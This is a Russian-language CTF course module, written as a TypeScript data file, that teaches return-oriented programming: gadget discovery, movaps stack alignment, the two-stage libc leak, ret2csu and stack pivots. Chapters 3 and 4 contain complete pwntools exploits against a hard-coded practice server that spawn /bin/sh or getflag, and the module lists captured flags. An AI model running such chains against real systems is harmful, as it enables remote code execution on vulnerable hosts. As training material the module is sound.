/**
 * Pwn Dojo p07 — «ROP: программирование возвращениями» (расширенная версия).
 * Гаджет как «инструкция» стек-машины, ROPgadget изнутри (runnable-парсер вывода),
 * выравнивание стека для system (movaps SIGSEGV — арифметика чётности qword-ов),
 * двухступенчатый каркас leak → base → вторая цепочка, ret2csu, stack pivot.
 * Материал: rop_rop, rop_shellcode, call_fcn_rop, rw, csaw18q_getit, speedrun4 (spbctf).
 */
import type { Module } from '@/data/types';

export const p07: Module = {
  id: 'p07',
  title: 'ROP: программирование возвращениями',
  tagline: 'NX запрещает исполнять твой код — но не запрещает исполнять чужой. Цепочка гаджетов на стеке тьюринг-полна: гаджеты, выравнивание movaps, leak→base→second, ret2csu, pivot.',
  icon: 'Swords',
  category: 'pwn',
  chapters: [
    {
      id: 'p07-ch1',
      title: 'Гаджет: минимальная «инструкция» ROP-машины',
      summary: 'ret-окончание как точка входа, pop-гаджеты как загрузка аргументов; как ROPgadget реально ищет гаджеты в байтах.',
      blocks: [
        { type: 'p', text: 'Мотивация: NX делает стек и кучу неисполняемыми, ASLR прячет libc — но ничего не мешает исполнять **уже существующий код** бинаря и libc, если склеить его из обломков. Ключевое наблюдение — в том, как работает `ret`: процессор снимает со стека адрес и передаёт туда управление. Значит, если переполнением контролировать **последовательность слов на стеке**, то после каждого `ret` управление уедет в следующее слово — а из него можно снова вернуться (`ret` почти везде рядом), и так по цепочке. Кадр переполнения превращается в «программу», где каждое слово — либо адрес куска кода, либо данные для него. Классическая теорема: при достаточном количестве гаджетов ROP тьюринг-полна — можно собрать любой алгоритм, вплоть до `execve` и полного обхода памяти.' },
        { type: 'p', text: '**Что такое гаджет.** Гаджет — это короткая последовательность инструкций, заканчивающаяся на `ret`, на которую можно прыгнуть **с середины**: не с начала настоящей функции, а с произвольного смещения в байтах кода. Почему с середины? Потому что x86 — поток байтов без «границ инструкций»: `ROPgadget` и `ropper` берут исполняемый сегмент и интерпретируют байты, начиная с **каждого** смещения, пока не встретят `ret` (0xC3). Так находятся последовательности, компилятор никогда не задумывал. Пример: байты `5F C3` — это `pop rdi; ret`, и они часто выпадают внутри чужого кода как «случайное» сочетание.' },
        { type: 'code', title: 'Как ROPgadget ищет гаджеты: мини-реализация на байтах', lang: 'python', runnable: true, code: `# Суть поиска: сканируем байты исполняемого сегмента с каждого смещения,
# декодируем короткие последовательности, отбираем оканчивающиеся на ret (0xC3).
# Здесь — упрощённый декодер по таблице самых нужных однобайтовых pop-кодов.
POP_NAMES = {0x5f: "rdi", 0x5e: "rsi", 0x5a: "rdx", 0x58: "rax", 0x59: "rcx"}

code = bytes.fromhex("4889c35fc35e415fc3c35f48c7c001000000c3")
#                    ^ внутри этого потока есть 5f c3, 5e 41 5f c3, c3, ...
gadgets = []
for start in range(len(code)):
    ins, i, ended = [], start, False
    while i < len(code) and len(ins) < 4:
        b = code[i]
        if b == 0xc3:            # ret — гаджет кончился
            ended = True
            break
        if b in POP_NAMES:
            ins.append("pop " + POP_NAMES[b])
            i += 1
        elif b == 0x41 and i + 1 < len(code) and 0x58 <= code[i + 1] <= 0x5f:
            ins.append("pop r" + str(8 + code[i + 1] - 0x58))   # REX.B: r8-r15
            i += 2
        else:
            break                # неизвестный байт — это смещение не гаджет
    if ended and ins:
        gadgets.append((start, " ; ".join(ins) + " ; ret"))

for off, g in gadgets:
    print(f"  code+{off:#04x} : {g}")
print("реальный ROPgadget делает то же, только декодером уровня capstone и по всем секциям")` },
        { type: 'code', title: 'Разбор реального вывода ROPgadget: парсер + сборка цепочки', lang: 'python', runnable: true, code: `# Типовой вывод ROPgadget --binary task (обрезан до нужного):
sample = """
Gadgets information
============
0x0000000000400693 : pop rdx ; ret
0x0000000000400711 : pop rsi ; pop r15 ; ret
0x0000000000400713 : pop rdi ; ret
0x0000000000400486 : ret
0x0000000000400550 : pop rdi ; ret

Unique gadgets found: 91
"""
import struct, re

def p64(x):
    return struct.pack("<Q", x)

gadgets = {}
for line in sample.splitlines():
    m = re.match(r"(0x[0-9a-f]+) : (.+)", line.strip())
    if m and m.group(2).endswith("ret"):
        gadgets[m.group(2)] = int(m.group(1), 16)

def find(name):
    for g, a in gadgets.items():
        if g.startswith(name):
            return a, g
    raise KeyError(name)   # dict держит последнее вхождение; ROPgadget в жизни
                           # печатает дубликаты — берут любой валидный

# Задача: собрать вызов write(1, read@got, 8) = write(rdi=1, rsi=GOT, rdx=8)
POP_RDI, g1 = find("pop rdi")
POP_RSI, g2 = find("pop rsi")
POP_RDX, g3 = find("pop rdx")
RET, _ = find("ret") if "ret" in gadgets else (0, "")

chain  = p64(POP_RDI) + p64(1)          # rdi = 1 (stdout)
chain += p64(POP_RSI) + p64(0x601020) + p64(0)  # rsi = GOT, r15 = мусор
chain += p64(POP_RDX) + p64(8)          # rdx = 8
chain += p64(0x4004e0)                  # сам write@plt
print(" Gadgets:", g1, hex(POP_RDI), "|", g2, hex(POP_RSI), "|", g3, hex(POP_RDX))
print(" Цепочка на стеке (qwords):")
for i in range(0, len(chain), 8):
    v = struct.unpack("<Q", chain[i:i+8])[0]
    print(f"   слот {i//8:2d}: {v:#018x}")
# Правило сборки: гаджет снимает свои регистры С ТЕГО ЖЕ стека, поэтому данные
# кладутся строго ПОСЛЕ адреса гаджета, в порядке pop-ов внутри него.` },
        { type: 'p', text: 'Числовой прогон раскладки: пусть переполнение даёт пейлоад `[pad 0x28 байт][pop rdi][1][pop rsi][GOT][0][pop rdx][8][write@plt]`. Уязвимая функция делает свой `ret` — `rsp` указывает на слот с `pop rdi`; процессор исполняет его, снимает `1` в `rdi`, `ret` уводит на `pop rsi`; тот снимает два слова (`GOT` и мусор в `r15`), `ret` уводит на `pop rdx` и так далее до `write@plt`. Каждый шаг — ровно один `ret` плюс фиксированное число `pop`-ов, поэтому **число слов между гаджетами жестко детерминировано**: ошибёшься на одно слово — вся цепочка уедет и, скорее всего, молча упадёт на невалидном адресе.' },
        { type: 'callout', variant: 'tip', title: 'Аргументы — в регистрах', text: 'Аргументы x86-64 по SysV ABI идут в `rdi, rsi, rdx, rcx, r8, r9`, поэтому базовые гаджеты — `pop rdi/rsi/rdx`. Аргумент-строка (например `/bin/sh`) — это указатель: берите его из .rodata бинаря или libc, либо кладите строку сами через `read` в .bss. Ищите гаджеты так: `ROPgadget --binary task | grep "pop rdi"`; если бинарь маленький и нужного нет — это не тупик, а повод для ret2csu (ch4).' },
      ],
    },
    {
      id: 'p07-ch2',
      title: 'Выравнивание стека: movaps SIGSEGV',
      summary: 'Почему верная цепочка с system падает: требование ABI $rsp \\bmod 16 = 8$ на входе функции и арифметика чётности qword-ов.',
      blocks: [
        { type: 'p', text: 'Симптом, знакомый каждому: адреса посчитаны верно, `system` вызывается — и процесс умирает с SIGSEGV где-то внутри libc, в инструкции `movaps xmm, [rsp+...]`. Это не «не тот libc» и не «битый пейлоад» в 99% случаев — это **выравнивание стека**. По SysV ABI процессор гарантирует функциям, что на входе (первая инструкция после `call`) $rsp \\bmod 16 = 8$ — потому что `call` положил 8-байтовый адрес возврата на 16-выровненный стек. `system` внутри полагается на это: компилятор встроил SSE-инструкцию `movaps`, которая **требует** $rsp \\bmod 16 = 0$ для адреса операнда. Нарушено — SIGSEGV, и ни один байт пейлоада не виноват.' },
        { type: 'p', text: '**Арифметика.** Всё считается в qword-ах. Пусть уязвимая функция вошла с выровненным стеком: её слот адреса возврата лежит на адресе $R$ c $R \\bmod 16 = 8$. Финальный `ret` уязвимой функции снимает его, и `rsp = R + 8` — теперь $rsp \\bmod 16 = 0$. Дальше каждый `pop` и каждый `ret` снимает по 8 байт, то есть **переключает чётность** $rsp \\bmod 16$ между 0 и 8. К моменту перехода на `system` съедено $c$ qword-ов пейлоада (включая сам слот с адресом `system`): на входе в `system` $rsp = R + 8c$, и ABI требует $8c \\equiv 0$ (mod 16) — то есть **$c$ чётно**. Если нечётно — вставляем пустой гаджет `ret` (он съедает один qword и меняет чётность): это и есть знаменитый «+1 ret».' },
        { type: 'code', title: 'Симулятор чётности: проверяем и чиним цепочку автоматически', lang: 'python', runnable: true, code: `# Модель: слот = 8 байт. Пейлоад — список токенов; 'ret'-гаджеты и pop'ы съедают
# qwords, финальный токен 'call system' фиксирует момент проверки выравнивания.
def chain_parity(tokens):
    """c = сколько qwords съедено К моменту входа в system (включая его слот)."""
    c = 0
    for t in tokens:
        c += 1                      # сам адрес гаджета/функции
        if t.startswith("pop"):
            c += t.count("pop")     # каждый pop снимает ещё qword со стека
        if t == "call system":
            break
    return c

def fix(tokens):
    c = chain_parity(tokens)
    if c % 2 == 1:                  # нечётно -> rsp mod 16 = 8+8*odd -> movaps упадёт
        i = tokens.index("call system")
        tokens = tokens[:i] + ["ret"] + tokens[i:]
    return tokens, chain_parity(tokens)

bad = ["pop rdi", "pop rsi", "pop rdx", "call system"]
good = ["pop rdi", "pop rsi", "pop rdx", "ret", "call system"]

for name, t in (("как было   ", bad), ("с +1 ret   ", good)):
    c = chain_parity(t)
    print(f"{name}: съедено qwords = {c}, {'ЧЁТНО -> movaps ок' if c % 2 == 0 else 'НЕЧЁТНО -> SIGSEGV в movaps'}")

t, c = fix(list(bad))
print("автофикс:", t, "-> c =", c, "(чётно:", c % 2 == 0, ")")

# Числовой пример: R = 0x7ffd12345678 (R mod 16 = 8), после ret уязвимой функции
R = 0x7ffd12345678
rsp_after_ret = R + 8
c = chain_parity(good)
rsp_at_system = R + 8 * c    # c qwords съедено от слота retaddr включительно
print(f"rsp на входе system = {rsp_at_system:#x}, mod 16 = {rsp_at_system % 16} "
      f"(ABI требует 8: {'ок' if rsp_at_system % 16 == 8 else 'ПАДЕНИЕ'})")` },
        { type: 'callout', variant: 'warn', title: 'Практическое правило', text: 'Цепочка вида `pop rdi; "/bin/sh"; system` — 3 qword-а до входа — нечётная, `system` падает в `movaps`. Классический фикс: `pop rdi; "/bin/sh"; ret; system`. Правило экономит часы дебага: **проверяй чётность съеденных qword-ов до всякого запуска**. Заметь: у `execve` и у `syscall`-обёрток такой проблемы нет — страдает именно `system` (и другие функции с SSE внутри).' },
        { type: 'p', text: 'Откуда берётся нечётность в реальных задачах: `pop rsi; pop r15; ret` съедает 3 qword-а сам (адрес + два значения), `pop rdi` — 2, `pop rdx` — 2; плюс слот самой функции. Чётность — просто сумма. В задаче rw (урок 08) это встретилось в чистом виде: `pop rdi` был найден «со смещением» — гаджет `0x40123b` указывал на **середину** настоящей последовательности (начинался с `pop`), что дополнительно сдвинуло раскладку — и цепочку чинили именно вставкой `ret`.' },
      ],
    },
    {
      id: 'p07-ch3',
      title: 'Двухступенчатый каркас: leak → base → вторая цепочка',
      summary: 'ASLR прячет libc, но не GOT бинаря: первый раунд печатает GOT, второй — стреляет. Разбор rop_rop (11653).',
      blocks: [
        { type: 'p', text: 'Проблема: гаджеты бинаря фиксированы (обычно non-PIE, адреса известны), но интересный код — `system`, `execve`, `/bin/sh` — лежит в libc, чья база при ASLR рандомизирована. Решение — **две ступени**: первая цепочка вызывает функцию вывода (`write(1, got, 8)` или `puts(got)`), которая печатает содержимое GOT-записи уже-резолвленной libc-функции; это живой libc-адрес. База считается вычитанием оффсета: $base = leak - offset_{libc}(fn)$, и **обязательная проверка** — $base \\bmod 4096 = 0$ (libc мапится постранично; если остаток не ноль — утечка распарсена неверно). Затем первая цепочка завершается `ret`-ом не в `exit`, а **обратно в `main`/уязвимую функцию** — и программа снова читает наш второй пейлоад: этап два стреляет уже по посчитанным адресам.' },
        { type: 'code', title: 'rop_rop (порт 11653): leak через write@plt → logic → execve', lang: 'python', runnable: false, code: `# Бинарь: logic() читает 0x100 байт в [rbp-0x20] -> ret-офсет 0x28.
# Гаджеты (из ch1): pop rdi 0x400713, pop rsi/r15 0x400711, pop rdx 0x400693.
# libc-2.31 дана; read@got = 0x601020 (уже резолвлен к моменту вызова).
from pwn import *
import time, re

POP_RDI, POP_RSI, POP_RDX = 0x400713, 0x400711, 0x400693
WRITE_PLT, READ_GOT, LOGIC, BSS = 0x4004e0, 0x601020, 0x400600, 0x601100

io = remote("109.233.56.90", 11653)
# СТУПЕНЬ 1: write(1, read@got, 8) -> leak; ret в logic() -> снова read
rop  = b"A" * 0x28
rop += p64(POP_RDI) + p64(1)
rop += p64(POP_RSI) + p64(READ_GOT) + p64(0)
rop += p64(POP_RDX) + p64(8)
rop += p64(WRITE_PLT)
rop += p64(LOGIC)                      # <- ключ каркаса: возврат в точку чтения
io.send(rop.ljust(0x100, b"\\x00"))
time.sleep(0.6)                        # цепочка пишет не мгновенно — пауза обязательна

leak = u64(io.recv(8).ljust(8, b"\\x00"))
libc = leak - 0x110140                  # offset read в данной libc-2.31
assert libc & 0xfff == 0, "плохой leak: base не выровнен на страницу"
log.success(f"libc base: {libc:#x}")

# СТУПЕНЬ 2: read(0, BSS, 0x20) кладёт "/bin/sh" в .bss, затем execve(BSS,0,0)
rop2  = b"A" * 0x28
rop2 += p64(POP_RDI) + p64(0)
rop2 += p64(POP_RSI) + p64(BSS) + p64(0)
rop2 += p64(POP_RDX) + p64(0x20)
rop2 += p64(0x4004f0)                   # read@plt
rop2 += p64(POP_RDI) + p64(BSS)         # rdi = указатель на "/bin/sh"
rop2 += p64(POP_RSI) + p64(0) + p64(0)
rop2 += p64(POP_RDX) + p64(0)
rop2 += p64(libc + 0xe5c45)             # execve
io.send(rop2.ljust(0x100, b"\\x00")); time.sleep(0.6)
io.send(b"/bin/sh\\x00".ljust(0x20, b"\\x00")); time.sleep(0.6)
io.sendline(b"cat /flag*")               # spbctf{cbd34143c83ff5c8a80ff884e72c32a737a7df91}` },
        { type: 'list', items: [
          '**Почему GOT, а не PLT**: в GOT лежит реальный libc-адрес (lazy binding уже отработал для использованных функций), а PLT — фиксированная заглушка бинаря. Ликать надо запись функции, которая **уже вызывалась** (иначе там ещё заглушка-резолвер).',
          '**Данные — в .bss, цепочка — на стеке**: стек переполнения вмещает ограниченный пейлоад; строки и указатели функций удобно класть `read`-ом в известный адрес .bss (rw-сегмент non-PIE бинаря фиксирован).',
          '**Паузы между send**: цепочка читает второй пейлоад не мгновенно — без `time.sleep(0.5..0.8)` первый байт второй ступени уезжает в тот же `read` и распадается.',
          '**Проверка leak**: `assert base & 0xfff == 0` — дешёвый детектор ошибок парсинга/оффсета; ловит «тихие» сдвиги на 1-2 байта раньше, чем SIGSEGV на удалёнке.',
        ] },
        { type: 'callout', variant: 'tip', title: 'Сокращённый вариант: ret2libc@plt без leak', text: 'Если нужные функции уже есть **в самом бинаре** — ступень с leak не нужна вовсе. csaw18q_getit: в .rodata лежит `/bin/sh` (0x402004), в PLT — `system` (0x401040): `pad(40) + ret + pop rdi + 0x402004 + system@plt` — и флаг. `ret` в начале — это то самое выравнивание из ch2 (gets-пейлоад без него нечётный).' },
      ],
    },
    {
      id: 'p07-ch4',
      title: 'ret2csu: когда pop rdi в бинаре нет',
      summary: 'Эпилог __libc_csu_init переливает rbx/rbp/r12-r15 в аргументные регистры и делает call [r12+rbx*8]: три аргумента из шести pop-ов.',
      blocks: [
        { type: 'p', text: 'Маленький бинарь может не содержать ни одного `pop rdi` — гаджетов «не хватает». Но в не-стрипнутых не-PIE бинарях до glibc 2.34 в конце `__libc_csu_init` лежит стандартный эпилог из шести `pop`-ов (`rbx, rbp, r12, r13, r14, r15; ret`), а перед ним — блок, который **переливает** эти регистры в аргументные: `mov rdx, r15; mov rsi, r14; mov edi, r13d; call [r12 + rbx*8]`. Это и есть ret2csu: контроль всех трёх первых аргументов и вызова произвольного указателя-функции, хоть простых pop-гаджетов и нет.' },
        { type: 'p', text: '**Механика по шагам, с числами.** Первый кусок (адрес, скажем, 0x4007fa): `pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret` — съедает **7** qword-ов. Кладём `rbx = 0`, `rbp = 1` — это не мусор: за `call [r12+rbx*8]` в epilogue стоит `add rsp, 8; pop rbx..r15; cmp rbx, 1; jne loop`, и пара `0/1` гарантирует, что цикл завершится с первого раза. `r12` — адрес ячейки памяти, где лежит указатель на вызываемую функцию (заметь: `call [r12]` читает указатель **из памяти**, поэтому в .bss нужен qword с адресом цели), `r13` → `edi` (первый аргумент, только младшие 32 бита), `r14` → `rsi`, `r15` → `rdx`. Второй кусок (0x4007e0) исполняет `call` и попадает в тот самый эпилог — он съедает **7** qword-ов-заполнителей (`add rsp, 8` + шесть `pop`-ов), после чего управление продолжается со следующего слова цепочки.' },
        { type: 'code', title: 'rop_shellcode (порт 11652): leak + csu-read в .bss + csu-call getflag', lang: 'python', runnable: false, code: `# Задача с подвохом: включён NO_NEW_PRIVS — execve("/bin/sh") теряет suid.
# Проверка прав у getflag смотрит на cmdline РОДИТЕЛЯ: значит, запускать
# /bin/getflag нужно ИЗ САМОГО процесса task (тогда getppid()/cmdline сходятся).
# Гаджеты: CSU_POP 0x4007fa, CSU_CALL 0x4007e0, POP_RDI 0x400803.
from pwn import *
import time, re

CSU_POP, CSU_CALL, POP_RDI = 0x4007fa, 0x4007e0, 0x400803
PUTS_PLT, READ_GOT, LOGIC = 0x400550, 0x601028, 0x400710
BSS, FPTR = 0x601100, 0x601140           # FPTR: ячейка с указателем execve

io = remote("109.233.56.90", 11652)
# 1) leak: puts(read@got)
rop  = b"A" * 0x28 + p64(POP_RDI) + p64(READ_GOT) + p64(PUTS_PLT)
# 2) csu: read(0, BSS, 0x50) — rdi=0, rsi=BSS, rdx=0x50
rop += p64(CSU_POP) + p64(0) + p64(1) + p64(READ_GOT) + p64(0) + p64(BSS) + p64(0x50)
rop += p64(CSU_CALL) + p64(0) * 7        # 7 qword-ов под эпилог
rop += p64(LOGIC)                        # 3) повторный read в стековый кадр
io.send(rop.ljust(0x100, b"\\x00")); time.sleep(0.8)

leak = u64(io.recvline().strip().ljust(8, b"\\x00"))
libc = leak - 0x110140
assert libc & 0xfff == 0
# данные в .bss: строка-путь + (BSS+0x40) = адрес execve из libc
io.send(b"/bin/getflag\\x00".ljust(0x40, b"\\x00") + p64(libc + 0xe5c45))
time.sleep(0.8)
# 4) финал: csu call [FPTR] = execve(BSS, 0, 0) — edi=BSS (младшие 32 бита ок, non-PIE)
rop2  = b"A" * 0x28
rop2 += p64(CSU_POP) + p64(0) + p64(1) + p64(FPTR) + p64(BSS) + p64(0) + p64(0)
rop2 += p64(CSU_CALL)
io.send(rop2.ljust(0x100, b"\\x00"))
# -> getflag: spbctf{765bd191ffe495409b5644e1c7928b031f1d9d5a}` },
        { type: 'callout', variant: 'tip', title: 'call_fcn_rop (11651): ret2csu + фейковый кадр', text: 'Вариант без libc: `win_fcn` проверяет `cmp [rbp-4], 0xcafebabe` и печатает флаг. Цепочка: csu-call читает **фейковый кадр** в .bss (`[rbp-0x20]=0xdeadbeef, [rbp-0x18]=-1, [rbp-0xc]=0x7f, [rbp-8]=0x80, [rbp-4]=0xcafebabe`), затем `pop rbp` = адрес кадра + `ret` на `0x4006ec` — инструкцию сравнения. Все проверки проходят честно, шеллкод не нужен: spbctf{3f4578621a6bba6f4be76dfe481cd85d357af5c1}. Приём важен как класс: **подмена rbp на контролируемый кадр** работает и вне csu (см. ch5).' },
        { type: 'p', text: 'Границы приёма: ret2csu требует не-стрипнутый бинарь с `__libc_csu_init` (в glibc 2.34+ функция убрана — там ищут аналогичные последовательности `pop rbx; pop rbp; pop r12; ...; mov rdx, r13; ...` в `__libc_start_main`-окрестностях, или применяют setcontext/SROP — за рамками модуля). `edi` из `r13d` — только 32 бита: адрес выше 4 ГБ через csu в первый аргумент не положить, для libc-адресов нужен другой путь (например, `pop rdi` из самого libc после leak).' },
      ],
    },
    {
      id: 'p07-ch5',
      title: 'Stack pivot и чеклист ROP-задачи',
      summary: 'Когда буфер мал: переезд стека в контролируемую область. Порядок действий на реальной задаче.',
      blocks: [
        { type: 'p', text: 'Если переполнение даёт лишь пару слотов после ret (или вообще только saved rbp), длинную цепочку туда не влезть. Решение — **pivot**: маленькая цепочка переключает `rsp` в контролируемую область (.bss, куча), куда заранее прочитана настоящая большая цепочка. Механика на пальцах: `leave` = `mov rsp, rbp; pop rbp` — после него `rsp` указывает на область, адрес которой был в saved rbp; каждый следующий `ret` шагает по ней. Поэтому частичное перекрытие saved rbp одним байтом (speedrun4: retaddr на 280-м байте недостижим при лимите 273, а saved rbp — на 272-м, достижим!) — это минимальный pivot: после `leave; ret` вся система координат стека уезжает в область, младший байт которой мы выбрали, где заранее выложен sled из пар `pop rbp; ret`, ведущий к реальной цепочке.' },
        { type: 'code', title: 'Варианты pivot (по возрастанию требований)', lang: 'text', code: `1) leave; ret          : rsp := rbp; затем pop rbp -> кадр «уезжает» в область
                          по адресу, который был в saved rbp (1 байт контроля!)
2) pop rsp; ret         : rsp := значение со стека напрямую (нужен такой гаджет)
3) xchg eax, esp; ret   : esp := eax (если eax контролируем prior-вызовом)
4) sled pop rbp; ret    : «шагаем» через область пейлоада до цепочки
                          (speedrun4: pad до saved rbp + 1 байт -> sled -> read-цепочка)` },
        { type: 'list', ordered: true, items: [
          '**checksec**: NX? PIE? RELRO? Canary? — определяет, возможен ли ROP вообще (NX: да) и какие цели доступны (Partial RELRO: GOT пиши, Full: нет).',
          '**ret-офсет**: точное расстояние до адреса возврата — `cyclic`/`De Bruijn` из pwntools по крашу в `$rsp`, не по догадкам.',
          '**Гаджеты**: `ROPgadget --binary task | grep -E "pop (rdi|rsi|rdx)|: ret$"`; нет нужных — ret2csu (ch4) или pivot в libc после leak.',
          '**Выравнивание**: посчитай чётность qword-ов до входа в `system` (ch2); нечётно — вставь `ret`.',
          '**Leak-ступень**: write/puts по GOT уже вызванной функции; проверка `base & 0xfff == 0`; возврат в `main`/уязвимую функцию для второго раунда.',
          '**Данные в .bss**: строки и указатели функций — через `read`, стек только для цепочки; suid-нюансы (rop_shellcode): execve из самого процесса, чтобы пройти cmdline-проверки.',
          '**Сборка и прогон**: паузы 0.5–0.8 c между send; локально — с данной libc (`LD_PRELOAD`/patchelf) перед удалёнкой.',
        ] },
        { type: 'callout', variant: 'info', title: 'Что ломает ROP', text: 'ROP лишь *использует* переполнение — единственная настоящая защита это не иметь его. `-fcf-protection=full` (endbr64-прологи: гаджет, начинающийся не с endbr64, выстрелит только в CET-железе, но софт-эмуляция всё ещё возможна), CFI-политики режут ассортимент гаджетов, full RELRO убивает запись в GOT, static-pie уменьшает число фиксированных адресов. Но и только: асимметрия «автору надо закрыть всё, тебе — найти один путь» сохраняется. Пи-Экс-Эль практика: сначала `checksec`, потом `ROPgadget`.' },
      ],
    },
  ],
};
